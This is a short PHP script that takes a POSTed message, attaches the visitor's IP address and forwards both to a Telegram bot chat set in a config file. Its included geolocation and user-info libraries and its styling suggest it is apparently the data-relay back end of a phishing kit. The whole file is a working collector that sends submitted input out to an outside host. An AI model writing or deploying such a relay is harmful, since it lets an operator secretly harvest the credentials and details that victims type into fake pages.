<?php
ini_set('display_errors', 1);
error_reporting(E_ALL);
$config = require 'config.php';
require("../libraries/UserInfo.php");
require_once('../libraries/geoplugin.class.php');
include "../setting/functions.php";
$botToken = $config['BOT_TOKEN'];
$chatId = $config['CHAT_ID'];
$ip = get_client_ip();
$message = $_POST['message'] ?? '';

// Get user IP address (handle proxies)
function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    return $_SERVER['REMOTE_ADDR'] ?? 'UNKNOWN';
}

$userIP = get_client_ip();
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'UNKNOWN';

// Emojis: 🚀✨
$rocket = "\u{1F680}";
$sparkles = "\u{2728}";

$emojiReady = "💀";

$fullMessage = "<b>🌐 IP: {$userIP}</b> <code>" . htmlspecialchars($message) . "</code>\n\n" ;

$url = "https://api.telegram.org/bot{$botToken}/sendMessage";

$data = [
    'chat_id' => $chatId,
    'text' => $fullMessage,
    "parse_mode" => "HTML",
];

$options = [
    'http' => [
        'header'  => "Content-type: application/json\r\n",
        'method'  => 'POST',
        'content' => json_encode($data),
    ],
];

$context = stream_context_create($options);
$result = file_get_contents($url, false, $context);

if ($result === FALSE) {
    http_response_code(500);
    echo json_encode(['error' => 'Failed to send message']);
} else {
    echo json_encode(['success' => 'Message sent']);
}
